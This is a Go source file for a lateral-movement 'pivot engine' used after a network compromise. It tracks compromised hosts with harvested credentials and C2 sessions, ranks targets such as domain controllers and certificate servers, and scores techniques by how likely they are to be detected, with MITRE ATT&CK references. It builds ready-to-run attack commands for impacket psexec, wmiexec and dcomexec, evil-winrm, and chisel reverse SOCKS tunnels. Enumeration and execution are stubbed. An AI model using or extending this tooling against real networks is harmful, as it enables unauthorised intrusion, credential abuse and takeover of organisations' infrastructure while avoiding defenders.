package pivot

import (
	"fmt"
	"math"
	"sort"
	"strings"
	"sync"
	"time"
)

type PrivilegeLevel string

const (
	PrivUser   PrivilegeLevel = "user"
	PrivAdmin  PrivilegeLevel = "admin"
	PrivSystem PrivilegeLevel = "system"
	PrivRoot   PrivilegeLevel = "root"
)

type TargetType string

const (
	TargetDomainController TargetType = "domain_controller"
	TargetExchange         TargetType = "exchange"
	TargetSQLServer        TargetType = "sql_server"
	TargetFileServer       TargetType = "file_server"
	TargetCAServer         TargetType = "ca_server"
	TargetADFS             TargetType = "adfs"
	TargetSCCM             TargetType = "sccm"
	TargetWSUS             TargetType = "wsus"
	TargetJumpBox          TargetType = "jump_box"
	TargetCitrix           TargetType = "citrix"
	TargetVPNGateway       TargetType = "vpn_gateway"
	TargetGeneric          TargetType = "generic"
)

type PivotTechnique string

const (
	TechSMBRelay    PivotTechnique = "smb_relay"
	TechWMIExec     PivotTechnique = "wmi_exec"
	TechPsExec      PivotTechnique = "psexec"
	TechWinRM       PivotTechnique = "winrm"
	TechSSH         PivotTechnique = "ssh"
	TechRDP         PivotTechnique = "rdp"
	TechDCOM        PivotTechnique = "dcom"
	TechSOCKSProxy  PivotTechnique = "socks_proxy"
	TechPortForward PivotTechnique = "port_forward"
	TechChisel      PivotTechnique = "chisel"
	TechLigolo      PivotTechnique = "ligolo"
)

type TunnelType string

const (
	TunnelSOCKS4      TunnelType = "socks4"
	TunnelSOCKS5      TunnelType = "socks5"
	TunnelHTTPConnect TunnelType = "http_connect"
	TunnelChisel      TunnelType = "chisel"
	TunnelLigolo      TunnelType = "ligolo"
	TunnelSSH         TunnelType = "ssh_tunnel"
)

type DetectionRisk string

const (
	RiskLow      DetectionRisk = "low"
	RiskMedium   DetectionRisk = "medium"
	RiskHigh     DetectionRisk = "high"
	RiskCritical DetectionRisk = "critical"
)

type EnumTechnique string

const (
	EnumARPScan         EnumTechnique = "arp_scan"
	EnumDNSZoneTransfer EnumTechnique = "dns_zone_transfer"
	EnumDNSReverse      EnumTechnique = "dns_reverse_lookup"
	EnumSMBShares       EnumTechnique = "smb_shares"
	EnumSMBSessions     EnumTechnique = "smb_sessions"
	EnumSMBUsers        EnumTechnique = "smb_users"
	EnumLDAP            EnumTechnique = "ldap_enum"
	EnumSNMPWalk        EnumTechnique = "snmp_walk"
	EnumServiceFP       EnumTechnique = "service_fingerprint"
)

type Credential struct {
	Username string `json:"username"`
	Domain   string `json:"domain"`
	Secret   string `json:"secret"`
	Type     string `json:"type"`
}

type NetworkInterface struct {
	Name    string `json:"name"`
	IP      string `json:"ip"`
	Netmask string `json:"netmask"`
	Gateway string `json:"gateway"`
	VLAN    int    `json:"vlan"`
}

type AccessPoint struct {
	ID             string             `json:"id"`
	Hostname       string             `json:"hostname"`
	IP             string             `json:"ip"`
	OS             string             `json:"os"`
	Arch           string             `json:"arch"`
	Privileges     PrivilegeLevel     `json:"privileges"`
	DomainJoined   bool               `json:"domain_joined"`
	Interfaces     []NetworkInterface `json:"interfaces"`
	Credentials    []Credential       `json:"credentials"`
	ToolsAvailable []string           `json:"tools_available"`
	C2SessionID    string             `json:"c2_session_id"`
	DiscoveredAt   time.Time          `json:"discovered_at"`
}

type HighValueTarget struct {
	IP            string     `json:"ip"`
	Hostname      string     `json:"hostname"`
	Type          TargetType `json:"type"`
	Priority      int        `json:"priority"`
	AttackSurface []string   `json:"attack_surface"`
	OS            string     `json:"os"`
	OpenPorts     []int      `json:"open_ports"`
	Services      []string   `json:"services"`
	Domain        string     `json:"domain"`
}

type Subnet struct {
	CIDR        string `json:"cidr"`
	Gateway     string `json:"gateway"`
	VLAN        int    `json:"vlan"`
	HostCount   int    `json:"host_count"`
	Description string `json:"description"`
}

type Host struct {
	IP       string   `json:"ip"`
	Hostname string   `json:"hostname"`
	MAC      string   `json:"mac"`
	OS       string   `json:"os"`
	Ports    []int    `json:"ports"`
	Services []string `json:"services"`
	Alive    bool     `json:"alive"`
}

type Service struct {
	IP       string `json:"ip"`
	Port     int    `json:"port"`
	Protocol string `json:"protocol"`
	Name     string `json:"name"`
	Version  string `json:"version"`
	Banner   string `json:"banner"`
}

type Route struct {
	Destination string `json:"destination"`
	Gateway     string `json:"gateway"`
	Interface   string `json:"interface"`
	Metric      int    `json:"metric"`
}

type FirewallRule struct {
	Source      string `json:"source"`
	Destination string `json:"destination"`
	Port        int    `json:"port"`
	Protocol    string `json:"protocol"`
	Action      string `json:"action"`
	Direction   string `json:"direction"`
}

type NetworkMap struct {
	Subnets   []Subnet       `json:"subnets"`
	Hosts     []Host         `json:"hosts"`
	Services  []Service      `json:"services"`
	Routes    []Route        `json:"routes"`
	Firewalls []FirewallRule `json:"firewalls"`
	ScannedAt time.Time      `json:"scanned_at"`
}

type PivotStep struct {
	SourceAP  string         `json:"source_ap"`
	TargetIP  string         `json:"target_ip"`
	Technique PivotTechnique `json:"technique"`
	Port      int            `json:"port"`
	Protocol  string         `json:"protocol"`
	Credential *Credential   `json:"credential,omitempty"`
	Tool      string         `json:"tool"`
	Command   string         `json:"command"`
	Risk      DetectionRisk  `json:"risk"`
}

type TunnelConfig struct {
	Type       TunnelType `json:"type"`
	ListenAddr string     `json:"listen_addr"`
	RemoteAddr string     `json:"remote_addr"`
	Auth       string     `json:"auth,omitempty"`
	Encryption bool       `json:"encryption"`
}

type PivotPlan struct {
	ID                   string        `json:"id"`
	Source               AccessPoint   `json:"source"`
	Target               HighValueTarget `json:"target"`
	Steps                []PivotStep   `json:"steps"`
	Tunnels              []TunnelConfig `json:"tunnels"`
	EstimatedDetectionRisk DetectionRisk `json:"estimated_detection_risk"`
	ToolsNeeded          []string      `json:"tools_needed"`
	EstimatedTime        string        `json:"estimated_time"`
	MITRETechniques      []string      `json:"mitre_techniques"`
	CreatedAt            time.Time     `json:"created_at"`
}

type PivotResult struct {
	PlanID      string        `json:"plan_id"`
	Success     bool          `json:"success"`
	StepsRun    int           `json:"steps_run"`
	StepResults []StepResult  `json:"step_results"`
	NewAccess   *AccessPoint  `json:"new_access,omitempty"`
	Duration    time.Duration `json:"duration"`
	Error       string        `json:"error,omitempty"`
}

type StepResult struct {
	Step    PivotStep `json:"step"`
	Success bool      `json:"success"`
	Output  string    `json:"output"`
	Error   string    `json:"error,omitempty"`
}

type Tunnel struct {
	ID         string     `json:"id"`
	Config     TunnelConfig `json:"config"`
	Status     string     `json:"status"`
	BytesIn    int64      `json:"bytes_in"`
	BytesOut   int64      `json:"bytes_out"`
	StartedAt  time.Time  `json:"started_at"`
}

type PortForwardConfig struct {
	LocalAddr  string `json:"local_addr"`
	RemoteAddr string `json:"remote_addr"`
	Protocol   string `json:"protocol"`
	Via        string `json:"via"`
}

type PortForward struct {
	ID     string            `json:"id"`
	Config PortForwardConfig `json:"config"`
	Status string            `json:"status"`
	Active bool              `json:"active"`
}

type TopologyNode struct {
	ID       string         `json:"id"`
	Label    string         `json:"label"`
	Type     string         `json:"type"`
	IP       string         `json:"ip"`
	Owned    bool           `json:"owned"`
	Priority int            `json:"priority"`
	Risk     DetectionRisk  `json:"risk"`
}

type TopologyEdge struct {
	Source    string         `json:"source"`
	Target   string         `json:"target"`
	Label    string         `json:"label"`
	Weight   int            `json:"weight"`
	Active   bool           `json:"active"`
}

type Topology struct {
	Nodes []TopologyNode `json:"nodes"`
	Edges []TopologyEdge `json:"edges"`
}

type SuggestedAction struct {
	Description string         `json:"description"`
	Technique   PivotTechnique `json:"technique"`
	Target      string         `json:"target"`
	Priority    int            `json:"priority"`
	Risk        DetectionRisk  `json:"risk"`
	Reason      string         `json:"reason"`
	MITRERef    string         `json:"mitre_ref"`
}

var targetValueScores = map[TargetType]int{
	TargetDomainController: 10,
	TargetCAServer:         9,
	TargetExchange:         8,
	TargetADFS:             8,
	TargetSQLServer:        7,
	TargetSCCM:             7,
	TargetWSUS:             6,
	TargetFileServer:       5,
	TargetJumpBox:          5,
	TargetCitrix:           5,
	TargetVPNGateway:       4,
	TargetGeneric:          2,
}

var techniqueRisk = map[PivotTechnique]DetectionRisk{
	TechSSH:         RiskLow,
	TechWinRM:       RiskLow,
	TechSOCKSProxy:  RiskLow,
	TechPortForward: RiskLow,
	TechChisel:      RiskLow,
	TechLigolo:      RiskLow,
	TechDCOM:        RiskMedium,
	TechWMIExec:     RiskMedium,
	TechRDP:         RiskMedium,
	TechPsExec:      RiskHigh,
	TechSMBRelay:    RiskHigh,
}

var techniqueMITRE = map[PivotTechnique]string{
	TechPsExec:      "T1569.002",
	TechWMIExec:     "T1047",
	TechWinRM:       "T1021.006",
	TechSSH:         "T1021.004",
	TechRDP:         "T1021.001",
	TechDCOM:        "T1021.003",
	TechSMBRelay:    "T1557.001",
	TechSOCKSProxy:  "T1090.001",
	TechPortForward: "T1090",
	TechChisel:      "T1572",
	TechLigolo:      "T1572",
}

var techniquePort = map[PivotTechnique]int{
	TechPsExec:  445,
	TechWMIExec: 135,
	TechWinRM:   5985,
	TechSSH:     22,
	TechRDP:     3389,
	TechDCOM:    135,
	TechSMBRelay: 445,
}

type PivotEngine struct {
	mu           sync.RWMutex
	accessPoints map[string]*AccessPoint
	networkMaps  map[string]*NetworkMap
	tunnels      map[string]*Tunnel
	portForwards map[string]*PortForward
	plans        map[string]*PivotPlan
	results      map[string]*PivotResult
}

func NewPivotEngine() *PivotEngine {
	return &PivotEngine{
		accessPoints: make(map[string]*AccessPoint),
		networkMaps:  make(map[string]*NetworkMap),
		tunnels:      make(map[string]*Tunnel),
		portForwards: make(map[string]*PortForward),
		plans:        make(map[string]*PivotPlan),
		results:      make(map[string]*PivotResult),
	}
}

func (pe *PivotEngine) AddAccessPoint(ap AccessPoint) error {
	pe.mu.Lock()
	defer pe.mu.Unlock()
	if ap.ID == "" {
		return fmt.Errorf("access point ID is required")
	}
	if ap.IP == "" {
		return fmt.Errorf("access point IP is required")
	}
	if ap.DiscoveredAt.IsZero() {
		ap.DiscoveredAt = time.Now()
	}
	pe.accessPoints[ap.ID] = &ap
	return nil
}

func (pe *PivotEngine) GetAccessPoints() []AccessPoint {
	pe.mu.RLock()
	defer pe.mu.RUnlock()
	result := make([]AccessPoint, 0, len(pe.accessPoints))
	for _, ap := range pe.accessPoints {
		result = append(result, *ap)
	}
	return result
}

func (pe *PivotEngine) MapNetwork(access AccessPoint) (*NetworkMap, error) {
	if access.ID == "" {
		return nil, fmt.Errorf("access point ID required")
	}

	netmap := &NetworkMap{
		ScannedAt: time.Now(),
	}

	for _, iface := range access.Interfaces {
		if iface.IP == "" || iface.Netmask == "" {
			continue
		}
		cidr := computeCIDR(iface.IP, iface.Netmask)
		subnet := Subnet{
			CIDR:    cidr,
			Gateway: iface.Gateway,
			VLAN:    iface.VLAN,
		}
		netmap.Subnets = append(netmap.Subnets, subnet)
	}

	enumTechniques := pe.selectEnumTechniques(access)
	for _, technique := range enumTechniques {
		hosts, services := pe.simulateEnum(technique, access)
		netmap.Hosts = append(netmap.Hosts, hosts...)
		netmap.Services = append(netmap.Services, services...)
	}

	netmap.Hosts = deduplicateHosts(netmap.Hosts)
	netmap.Services = deduplicateServices(netmap.Services)

	for _, subnet := range netmap.Subnets {
		count := 0
		for _, h := range netmap.Hosts {
			if isInSubnet(h.IP, subnet.CIDR) {
				count++
			}
		}
		subnet.HostCount = count
	}

	pe.mu.Lock()
	pe.networkMaps[access.ID] = netmap
	pe.mu.Unlock()

	return netmap, nil
}

func (pe *PivotEngine) selectEnumTechniques(ap AccessPoint) []EnumTechnique {
	techniques := []EnumTechnique{EnumARPScan, EnumServiceFP}

	if ap.DomainJoined {
		techniques = append(techniques, EnumLDAP, EnumDNSZoneTransfer, EnumDNSReverse)
	}

	if ap.Privileges == PrivAdmin || ap.Privileges == PrivSystem || ap.Privileges == PrivRoot {
		techniques = append(techniques, EnumSMBShares, EnumSMBSessions, EnumSMBUsers)
	}

	if hasToolAvailable(ap.ToolsAvailable, "snmpwalk") {
		techniques = append(techniques, EnumSNMPWalk)
	}

	return techniques
}

func (pe *PivotEngine) simulateEnum(technique EnumTechnique, _ AccessPoint) ([]Host, []Service) {
	// Returns empty slices — real implementation would dispatch to actual enumeration tools
	return nil, nil
}

func (pe *PivotEngine) IdentifyTargets(netmap *NetworkMap) []HighValueTarget {
	var targets []HighValueTarget

	for _, host := range netmap.Hosts {
		targetType := classifyHost(host)
		if targetType == TargetGeneric && len(host.Ports) == 0 {
			continue
		}

		hvt := HighValueTarget{
			IP:            host.IP,
			Hostname:      host.Hostname,
			Type:          targetType,
			Priority:      targetValueScores[targetType],
			OS:            host.OS,
			OpenPorts:     host.Ports,
			Services:      host.Services,
			AttackSurface: identifyAttackSurface(host),
		}
		targets = append(targets, hvt)
	}

	sort.Slice(targets, func(i, j int) bool {
		return targets[i].Priority > targets[j].Priority
	})

	return targets
}

func classifyHost(host Host) TargetType {
	hn := strings.ToLower(host.Hostname)
	services := strings.Join(host.Services, " ")
	lower := strings.ToLower(services)

	if containsAny(hn, []string{"dc", "ad", "domain"}) || containsAny(lower, []string{"ldap", "kerberos"}) {
		if hasPort(host.Ports, 88) || hasPort(host.Ports, 389) || hasPort(host.Ports, 636) {
			return TargetDomainController
		}
	}
	if containsAny(hn, []string{"exch", "mail", "mx"}) || hasPort(host.Ports, 443) && containsAny(lower, []string{"owa", "exchange"}) {
		return TargetExchange
	}
	if containsAny(hn, []string{"sql", "db", "database"}) || hasPort(host.Ports, 1433) || hasPort(host.Ports, 3306) || hasPort(host.Ports, 5432) {
		return TargetSQLServer
	}
	if containsAny(hn, []string{"file", "nas", "share", "fs"}) || (hasPort(host.Ports, 445) && hasPort(host.Ports, 139)) {
		return TargetFileServer
	}
	if containsAny(hn, []string{"ca", "pki", "cert"}) || containsAny(lower, []string{"certificate"}) {
		return TargetCAServer
	}
	if containsAny(hn, []string{"adfs", "sts", "federation"}) {
		return TargetADFS
	}
	if containsAny(hn, []string{"sccm", "mecm", "configmgr"}) {
		return TargetSCCM
	}
	if containsAny(hn, []string{"wsus", "update"}) {
		return TargetWSUS
	}
	if containsAny(hn, []string{"jump", "bastion", "hop"}) {
		return TargetJumpBox
	}
	if containsAny(hn, []string{"citrix", "xenapp", "netscaler"}) {
		return TargetCitrix
	}
	if containsAny(hn, []string{"vpn", "gateway", "fw"}) {
		return TargetVPNGateway
	}
	return TargetGeneric
}

func identifyAttackSurface(host Host) []string {
	var surface []string
	for _, port := range host.Ports {
		switch port {
		case 21:
			surface = append(surface, "ftp")
		case 22:
			surface = append(surface, "ssh")
		case 23:
			surface = append(surface, "telnet")
		case 25, 587:
			surface = append(surface, "smtp")
		case 53:
			surface = append(surface, "dns")
		case 80, 443, 8080, 8443:
			surface = append(surface, "web")
		case 88:
			surface = append(surface, "kerberos")
		case 135:
			surface = append(surface, "rpc")
		case 139, 445:
			surface = append(surface, "smb")
		case 389, 636:
			surface = append(surface, "ldap")
		case 1433:
			surface = append(surface, "mssql")
		case 3306:
			surface = append(surface, "mysql")
		case 3389:
			surface = append(surface, "rdp")
		case 5432:
			surface = append(surface, "postgres")
		case 5985, 5986:
			surface = append(surface, "winrm")
		case 6379:
			surface = append(surface, "redis")
		case 8500:
			surface = append(surface, "consul")
		case 9200:
			surface = append(surface, "elasticsearch")
		case 27017:
			surface = append(surface, "mongodb")
		}
	}
	return surface
}

func (pe *PivotEngine) PlanRoute(source AccessPoint, target HighValueTarget) *PivotPlan {
	plan := &PivotPlan{
		ID:        fmt.Sprintf("plan-%s-%s", source.ID, target.IP),
		Source:    source,
		Target:    target,
		CreatedAt: time.Now(),
	}

	techniques := pe.rankTechniques(source, target)
	if len(techniques) == 0 {
		plan.EstimatedDetectionRisk = RiskCritical
		return plan
	}

	var toolsNeeded []string
	var mitreRefs []string
	worstRisk := RiskLow

	for _, tech := range techniques {
		step := PivotStep{
			SourceAP:  source.ID,
			TargetIP:  target.IP,
			Technique: tech,
			Port:      techniquePort[tech],
			Protocol:  "tcp",
			Tool:      techniqueToTool(tech),
			Command:   generateCommand(tech, source, target),
			Risk:      techniqueRisk[tech],
		}

		if len(source.Credentials) > 0 {
			cred := source.Credentials[0]
			step.Credential = &cred
		}

		plan.Steps = append(plan.Steps, step)
		toolsNeeded = append(toolsNeeded, step.Tool)

		if ref, ok := techniqueMITRE[tech]; ok {
			mitreRefs = append(mitreRefs, ref)
		}

		risk := techniqueRisk[tech]
		if riskLevel(risk) > riskLevel(worstRisk) {
			worstRisk = risk
		}

		break // Use best technique only; fallbacks are alternatives
	}

	needsTunnel := !isDirectlyReachable(source, target)
	if needsTunnel {
		tunnel := TunnelConfig{
			Type:       TunnelSOCKS5,
			ListenAddr: fmt.Sprintf("127.0.0.1:%d", 1080),
			RemoteAddr: fmt.Sprintf("%s:%d", target.IP, plan.Steps[0].Port),
			Encryption: true,
		}
		plan.Tunnels = append(plan.Tunnels, tunnel)
	}

	plan.ToolsNeeded = deduplicateStrings(toolsNeeded)
	plan.MITRETechniques = deduplicateStrings(mitreRefs)
	plan.EstimatedDetectionRisk = worstRisk
	plan.EstimatedTime = estimateTime(plan)

	pe.mu.Lock()
	pe.plans[plan.ID] = plan
	pe.mu.Unlock()

	return plan
}

func (pe *PivotEngine) rankTechniques(source AccessPoint, target HighValueTarget) []PivotTechnique {
	type scored struct {
		tech  PivotTechnique
		score float64
	}

	candidates := []PivotTechnique{
		TechSSH, TechWinRM, TechWMIExec, TechPsExec, TechDCOM, TechRDP, TechSMBRelay,
	}

	var scored_ []scored
	for _, tech := range candidates {
		port := techniquePort[tech]
		if port > 0 && !hasPort(target.OpenPorts, port) {
			continue
		}

		s := 10.0
		risk := techniqueRisk[tech]
		switch risk {
		case RiskLow:
			s += 4
		case RiskMedium:
			s += 2
		case RiskHigh:
			s -= 2
		case RiskCritical:
			s -= 5
		}

		tool := techniqueToTool(tech)
		if hasToolAvailable(source.ToolsAvailable, tool) {
			s += 3
		}

		if (source.Privileges == PrivAdmin || source.Privileges == PrivSystem) && (tech == TechWMIExec || tech == TechPsExec) {
			s += 2
		}

		if tech == TechSSH && strings.Contains(strings.ToLower(target.OS), "linux") {
			s += 3
		}
		if tech == TechWinRM && strings.Contains(strings.ToLower(target.OS), "windows") {
			s += 2
		}

		scored_ = append(scored_, scored{tech: tech, score: s})
	}

	sort.Slice(scored_, func(i, j int) bool {
		return scored_[i].score > scored_[j].score
	})

	result := make([]PivotTechnique, len(scored_))
	for i, s := range scored_ {
		result[i] = s.tech
	}
	return result
}

func (pe *PivotEngine) Execute(plan *PivotPlan) (*PivotResult, error) {
	if plan == nil {
		return nil, fmt.Errorf("plan is nil")
	}
	if len(plan.Steps) == 0 {
		return nil, fmt.Errorf("plan has no steps")
	}

	start := time.Now()
	result := &PivotResult{
		PlanID: plan.ID,
	}

	for i, step := range plan.Steps {
		stepResult := StepResult{
			Step: step,
		}

		// Real implementation would dispatch to C2/tool execution
		stepResult.Output = fmt.Sprintf("Executing %s against %s via %s (port %d)",
			step.Technique, step.TargetIP, step.Tool, step.Port)
		stepResult.Success = false // Actual execution would set this

		result.StepResults = append(result.StepResults, stepResult)
		result.StepsRun = i + 1

		if !stepResult.Success && i < len(plan.Steps)-1 {
			continue // Try next step as fallback
		}
		if stepResult.Success {
			result.Success = true
			result.NewAccess = &AccessPoint{
				ID:           fmt.Sprintf("ap-%s-%d", plan.Target.IP, time.Now().Unix()),
				Hostname:     plan.Target.Hostname,
				IP:           plan.Target.IP,
				OS:           plan.Target.OS,
				Privileges:   PrivUser,
				DiscoveredAt: time.Now(),
			}
			break
		}
	}

	result.Duration = time.Since(start)

	pe.mu.Lock()
	pe.results[plan.ID] = result
	pe.mu.Unlock()

	return result, nil
}

func (pe *PivotEngine) DiscoverServices(subnet string) []Service {
	pe.mu.RLock()
	defer pe.mu.RUnlock()

	var services []Service
	for _, netmap := range pe.networkMaps {
		for _, svc := range netmap.Services {
			if isInSubnet(svc.IP, subnet) {
				services = append(services, svc)
			}
		}
	}
	return services
}

func (pe *PivotEngine) TunnelSetup(config TunnelConfig) (*Tunnel, error) {
	if config.ListenAddr == "" {
		return nil, fmt.Errorf("listen address required")
	}
	if config.RemoteAddr == "" {
		return nil, fmt.Errorf("remote address required")
	}

	tunnel := &Tunnel{
		ID:        fmt.Sprintf("tun-%d", time.Now().UnixNano()),
		Config:    config,
		Status:    "configured",
		StartedAt: time.Now(),
	}

	pe.mu.Lock()
	pe.tunnels[tunnel.ID] = tunnel
	pe.mu.Unlock()

	return tunnel, nil
}

func (pe *PivotEngine) PortForwardSetup(config PortForwardConfig) (*PortForward, error) {
	if config.LocalAddr == "" || config.RemoteAddr == "" {
		return nil, fmt.Errorf("local and remote addresses required")
	}

	pf := &PortForward{
		ID:     fmt.Sprintf("pf-%d", time.Now().UnixNano()),
		Config: config,
		Status: "configured",
		Active: false,
	}

	pe.mu.Lock()
	pe.portForwards[pf.ID] = pf
	pe.mu.Unlock()

	return pf, nil
}

func (pe *PivotEngine) GetTopology() *Topology {
	pe.mu.RLock()
	defer pe.mu.RUnlock()

	topo := &Topology{}

	for _, ap := range pe.accessPoints {
		topo.Nodes = append(topo.Nodes, TopologyNode{
			ID:    ap.ID,
			Label: ap.Hostname,
			Type:  "access_point",
			IP:    ap.IP,
			Owned: true,
		})
	}

	for _, netmap := range pe.networkMaps {
		for _, host := range netmap.Hosts {
			nodeID := fmt.Sprintf("host-%s", host.IP)
			_, owned := pe.accessPoints[nodeID]
			topo.Nodes = append(topo.Nodes, TopologyNode{
				ID:    nodeID,
				Label: host.Hostname,
				Type:  "host",
				IP:    host.IP,
				Owned: owned,
			})
		}
	}

	for _, tunnel := range pe.tunnels {
		topo.Edges = append(topo.Edges, TopologyEdge{
			Source: tunnel.Config.ListenAddr,
			Target: tunnel.Config.RemoteAddr,
			Label:  string(tunnel.Config.Type),
			Active: tunnel.Status == "active",
		})
	}

	return topo
}

func (pe *PivotEngine) ScoreTarget(target HighValueTarget) float64 {
	base := float64(targetValueScores[target.Type])
	surfaceBonus := math.Min(float64(len(target.AttackSurface))*0.5, 3.0)
	portBonus := math.Min(float64(len(target.OpenPorts))*0.3, 2.0)
	return base + surfaceBonus + portBonus
}

func (pe *PivotEngine) SuggestNextMove(current AccessPoint) []SuggestedAction {
	pe.mu.RLock()
	netmap := pe.networkMaps[current.ID]
	pe.mu.RUnlock()

	if netmap == nil {
		return []SuggestedAction{{
			Description: "Map the internal network first",
			Technique:   TechPortForward,
			Priority:    10,
			Risk:        RiskLow,
			Reason:      "No network map available from this access point",
		}}
	}

	targets := pe.IdentifyTargets(netmap)
	var suggestions []SuggestedAction

	for _, target := range targets {
		if _, exists := pe.accessPoints[target.IP]; exists {
			continue
		}

		techniques := pe.rankTechniques(current, target)
		if len(techniques) == 0 {
			continue
		}

		bestTech := techniques[0]
		suggestions = append(suggestions, SuggestedAction{
			Description: fmt.Sprintf("Pivot to %s (%s) via %s", target.Hostname, target.IP, bestTech),
			Technique:   bestTech,
			Target:      target.IP,
			Priority:    target.Priority,
			Risk:        techniqueRisk[bestTech],
			Reason:      fmt.Sprintf("High-value %s target with %d open ports", target.Type, len(target.OpenPorts)),
			MITRERef:    techniqueMITRE[bestTech],
		})
	}

	sort.Slice(suggestions, func(i, j int) bool {
		return suggestions[i].Priority > suggestions[j].Priority
	})

	if len(suggestions) > 10 {
		suggestions = suggestions[:10]
	}

	return suggestions
}

// --- helpers ---

func computeCIDR(ip, netmask string) string {
	parts := strings.Split(netmask, ".")
	bits := 0
	for _, p := range parts {
		var n int
		fmt.Sscanf(p, "%d", &n)
		for n > 0 {
			bits += n & 1
			n >>= 1
		}
	}
	ipParts := strings.Split(ip, ".")
	if len(ipParts) >= 3 {
		return fmt.Sprintf("%s.%s.%s.0/%d", ipParts[0], ipParts[1], ipParts[2], bits)
	}
	return fmt.Sprintf("%s/%d", ip, bits)
}

func isInSubnet(ip, cidr string) bool {
	cidrParts := strings.Split(cidr, "/")
	if len(cidrParts) != 2 {
		return false
	}
	subnetIP := cidrParts[0]
	subParts := strings.Split(subnetIP, ".")
	ipParts := strings.Split(ip, ".")
	if len(subParts) < 3 || len(ipParts) < 3 {
		return false
	}
	return subParts[0] == ipParts[0] && subParts[1] == ipParts[1] && subParts[2] == ipParts[2]
}

func isDirectlyReachable(source AccessPoint, target HighValueTarget) bool {
	for _, iface := range source.Interfaces {
		cidr := computeCIDR(iface.IP, iface.Netmask)
		if isInSubnet(target.IP, cidr) {
			return true
		}
	}
	return false
}

func hasPort(ports []int, port int) bool {
	for _, p := range ports {
		if p == port {
			return true
		}
	}
	return false
}

func hasToolAvailable(tools []string, tool string) bool {
	tl := strings.ToLower(tool)
	for _, t := range tools {
		if strings.ToLower(t) == tl {
			return true
		}
	}
	return false
}

func containsAny(s string, subs []string) bool {
	lower := strings.ToLower(s)
	for _, sub := range subs {
		if strings.Contains(lower, strings.ToLower(sub)) {
			return true
		}
	}
	return false
}

func techniqueToTool(tech PivotTechnique) string {
	switch tech {
	case TechPsExec:
		return "impacket-psexec"
	case TechWMIExec:
		return "impacket-wmiexec"
	case TechWinRM:
		return "evil-winrm"
	case TechSSH:
		return "ssh"
	case TechRDP:
		return "xfreerdp"
	case TechDCOM:
		return "impacket-dcomexec"
	case TechSMBRelay:
		return "impacket-ntlmrelayx"
	case TechSOCKSProxy:
		return "chisel"
	case TechPortForward:
		return "socat"
	case TechChisel:
		return "chisel"
	case TechLigolo:
		return "ligolo-ng"
	}
	return "unknown"
}

func generateCommand(tech PivotTechnique, source AccessPoint, target HighValueTarget) string {
	cred := ""
	if len(source.Credentials) > 0 {
		c := source.Credentials[0]
		if c.Domain != "" {
			cred = fmt.Sprintf("%s/%s", c.Domain, c.Username)
		} else {
			cred = c.Username
		}
	}

	switch tech {
	case TechPsExec:
		return fmt.Sprintf("impacket-psexec %s@%s", cred, target.IP)
	case TechWMIExec:
		return fmt.Sprintf("impacket-wmiexec %s@%s", cred, target.IP)
	case TechWinRM:
		return fmt.Sprintf("evil-winrm -i %s -u %s", target.IP, cred)
	case TechSSH:
		return fmt.Sprintf("ssh %s@%s", cred, target.IP)
	case TechRDP:
		return fmt.Sprintf("xfreerdp /v:%s /u:%s", target.IP, cred)
	case TechDCOM:
		return fmt.Sprintf("impacket-dcomexec %s@%s", cred, target.IP)
	case TechChisel:
		return fmt.Sprintf("chisel server -p 8080 --reverse & chisel client %s:8080 R:socks", source.IP)
	case TechLigolo:
		return fmt.Sprintf("ligolo-ng -selfcert -laddr 0.0.0.0:11601")
	}
	return ""
}

func riskLevel(r DetectionRisk) int {
	switch r {
	case RiskLow:
		return 1
	case RiskMedium:
		return 2
	case RiskHigh:
		return 3
	case RiskCritical:
		return 4
	}
	return 0
}

func estimateTime(plan *PivotPlan) string {
	minutes := len(plan.Steps)*2 + len(plan.Tunnels)*3
	if minutes < 5 {
		return "< 5 minutes"
	}
	return fmt.Sprintf("~%d minutes", minutes)
}

func deduplicateHosts(hosts []Host) []Host {
	seen := make(map[string]bool)
	var result []Host
	for _, h := range hosts {
		if !seen[h.IP] {
			seen[h.IP] = true
			result = append(result, h)
		}
	}
	return result
}

func deduplicateServices(services []Service) []Service {
	seen := make(map[string]bool)
	var result []Service
	for _, s := range services {
		key := fmt.Sprintf("%s:%d", s.IP, s.Port)
		if !seen[key] {
			seen[key] = true
			result = append(result, s)
		}
	}
	return result
}

func deduplicateStrings(s []string) []string {
	seen := make(map[string]bool)
	var result []string
	for _, v := range s {
		if !seen[v] {
			seen[v] = true
			result = append(result, v)
		}
	}
	return result
}
